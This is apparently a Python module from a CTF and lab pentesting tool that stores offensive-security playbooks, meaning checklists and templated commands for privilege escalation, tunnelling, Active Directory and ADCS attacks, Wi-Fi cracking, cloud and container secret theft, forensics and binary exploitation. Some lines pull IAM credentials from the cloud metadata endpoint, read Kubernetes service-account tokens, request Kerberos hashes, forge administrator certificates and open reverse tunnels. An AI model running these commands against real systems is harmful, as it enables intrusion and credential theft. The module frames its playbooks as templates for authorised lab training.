"""Advanced playbooks: formal checklists and copy-ready commands.

Commands are templates for authorised CTF/lab targets only; Djn Phantom
presents them for review and copying. Execution, where offered, goes
through the safe runner gate with explicit confirmation.
"""
from __future__ import annotations


def _pb(title, items, commands):
    return {"title": title, "items": items, "commands": commands}


ADVANCED_PLAYBOOKS = {
    "linux_privesc": _pb("Linux privilege escalation", [
        "Record identity, groups, kernel and distribution before changing anything.",
        "Check sudo rights and sudo version-specific issues.",
        "Enumerate SUID/SGID binaries and file capabilities.",
        "Inspect cron jobs, systemd timers and writable service files.",
        "Look for writable PATH directories, scripts run by root, and Docker/LXD group membership.",
        "Search the file system for credentials, backups and configuration secrets.",
        "Run linPEAS in the lab and review highlighted findings manually.",
    ], [
        "id; groups; uname -a; cat /etc/os-release",
        "sudo -l",
        "find / -perm -4000 -type f 2>/dev/null",
        "getcap -r / 2>/dev/null",
        "cat /etc/crontab; ls -la /etc/cron*",
        "find / -writable -type d 2>/dev/null | head -50",
    ]),
    "windows_privesc": _pb("Windows privilege escalation", [
        "Record identity, privileges and group memberships (whoami /all).",
        "Check token privileges such as SeImpersonatePrivilege.",
        "Enumerate services with weak permissions and unquoted service paths.",
        "Check AlwaysInstallElevated, autoruns, scheduled tasks and stored credentials.",
        "Inspect registry, unattended-install files and web configuration secrets.",
        "Run winPEAS in the lab and verify each finding before acting on it.",
    ], [
        "whoami /all",
        "net user; net localgroup administrators",
        "wmic service get name,pathname,startmode | findstr /i /v \"C:\\Windows\"",
        "reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated",
        "schtasks /query /fo LIST /v",
        "cmdkey /list",
    ]),
    "pivoting": _pb("Pivoting and tunnelling", [
        "Map the internal network reachable from the foothold before tunnelling.",
        "Prefer ligolo-ng for a TUN interface; use chisel for SOCKS or port forwards.",
        "Generate a proxychains configuration pointing at the local SOCKS port.",
        "Record routes and forwarded ports in the challenge notes.",
        "Keep tunnel traffic within the authorised lab network.",
    ], [
        "ligolo-proxy -selfcert -laddr 0.0.0.0:11601",
        "./agent -connect {target}:11601 -ignore-cert",
        "chisel server --port 8000 --reverse",
        "./chisel client {target}:8000 R:1080:socks",
        "proxychains -q nmap -sT -Pn {target}",
        "ssh -D 1080 -N user@{target}",
    ]),
    "active_directory": _pb("Active Directory (advanced)", [
        "Enumerate users, groups, trusts and password policy with valid or null access.",
        "Check AS-REP roastable and Kerberoastable accounts.",
        "Collect BloodHound data and review shortest paths to high-value groups.",
        "Review ACL abuse paths, delegation settings and LAPS/gMSA read access.",
        "Check for coercion and relay opportunities only inside the lab.",
        "Record every credential in the loot store with its source.",
    ], [
        "netexec smb {target} -u '' -p '' --users",
        "impacket-GetNPUsers -dc-ip {target} -request -format hashcat domain/",
        "impacket-GetUserSPNs -dc-ip {target} -request domain/user:password",
        "bloodhound-python -d domain -u user -p password -dc {target} -c All",
        "ldapsearch -x -H ldap://{target} -b 'DC=domain,DC=local'",
        "kerbrute userenum --dc {target} -d domain users.txt",
    ]),
    "adcs": _pb("AD Certificate Services (ADCS)", [
        "Enumerate certificate templates and enrolment rights with certipy.",
        "Review ESC1-ESC15 conditions: enrollee-supplied subject, weak ACLs, "
        "enrolment agent rights, HTTP enrolment endpoints.",
        "Confirm template requirements (manager approval, authorised signatures) "
        "before attempting any request.",
        "Record issued certificates and resulting authentication in the timeline.",
    ], [
        "certipy find -u user@domain -p password -dc-ip {target} -vulnerable",
        "certipy req -u user@domain -p password -ca CA-NAME -template Template -upn administrator@domain",
        "certipy auth -pfx administrator.pfx -dc-ip {target}",
    ]),
    "wireless": _pb("Wireless", [
        "Confirm the adapter supports monitor mode and identify the lab network.",
        "Capture a WPA handshake or PMKID from the authorised lab access point.",
        "Check WPS and default-credential exposure on lab equipment only.",
        "Crack captures offline with hashcat mode 22000.",
        "Never deauthenticate or attack networks outside the lab.",
    ], [
        "iwconfig",
        "sudo airmon-ng start wlan0",
        "sudo airodump-ng wlan0mon",
        "hcxdumptool -i wlan0mon -o capture.pcapng --enable_status=1",
        "hashcat -m 22000 capture.hc22000 /usr/share/wordlists/rockyou.txt",
    ]),
    "cloud_containers": _pb("Cloud and containers", [
        "Check instance metadata endpoints from inside the lab workload only.",
        "Enumerate IAM permissions and storage buckets with provided lab credentials.",
        "Inspect container capabilities, mounts, sockets and privileged mode.",
        "For Kubernetes, review service-account tokens, kubelet and etcd exposure.",
        "Search environment variables and image layers for embedded secrets.",
    ], [
        "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "aws sts get-caller-identity",
        "capsh --print",
        "ls -la /var/run/docker.sock; env | sort",
        "kubectl auth can-i --list",
        "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
    ]),
    "forensics_stego": _pb("Forensics and steganography", [
        "Hash the evidence first and work on a copy.",
        "Identify the real file type, metadata and embedded files.",
        "For images: EXIF, LSB channels, colour planes and appended archives.",
        "For audio: spectrogram and DTMF/morse decoding.",
        "For captures: protocol hierarchy, conversations and exported objects.",
        "Build a timeline and record IOCs in the loot store.",
    ], [
        "file evidence.bin; sha256sum evidence.bin",
        "exiftool evidence.jpg",
        "binwalk evidence.bin",
        "strings -n 8 evidence.bin | head -100",
        "tshark -r capture.pcap -q -z io,phs",
        "zsteg evidence.png",
    ]),
    "reverse_pwn": _pb("Reverse engineering and pwn", [
        "Identify architecture, protections (checksec) and linked libraries.",
        "Extract strings and symbols; open in Ghidra or radare2.",
        "Trace execution with ltrace/strace in the sandbox.",
        "Find the crash offset with a cyclic pattern and verify control of RIP/EIP.",
        "Search ROP gadgets and check one_gadget constraints against the provided libc.",
        "Build the exploit with pwntools against the local copy first.",
    ], [
        "file ./challenge; checksec --file=./challenge",
        "strings -n 6 ./challenge | head -100",
        "ltrace ./challenge; strace -f ./challenge",
        "python3 -c \"from pwn import *; print(cyclic(200).decode())\"",
        "ROPgadget --binary ./challenge | head -50",
        "one_gadget libc.so.6",
    ]),
}


def list_playbooks() -> list[dict]:
    return [{"key": key, "title": pb["title"]} for key, pb in ADVANCED_PLAYBOOKS.items()]


def get_playbook(key: str, target: str = "") -> dict:
    if key not in ADVANCED_PLAYBOOKS:
        raise ValueError(f"Unknown playbook '{key}'. Available: "
                         f"{', '.join(ADVANCED_PLAYBOOKS)}")
    pb = ADVANCED_PLAYBOOKS[key]
    replacement = target or "<target>"
    return {"key": key, "title": pb["title"], "items": list(pb["items"]),
            "commands": [c.replace("{target}", replacement) for c in pb["commands"]]}
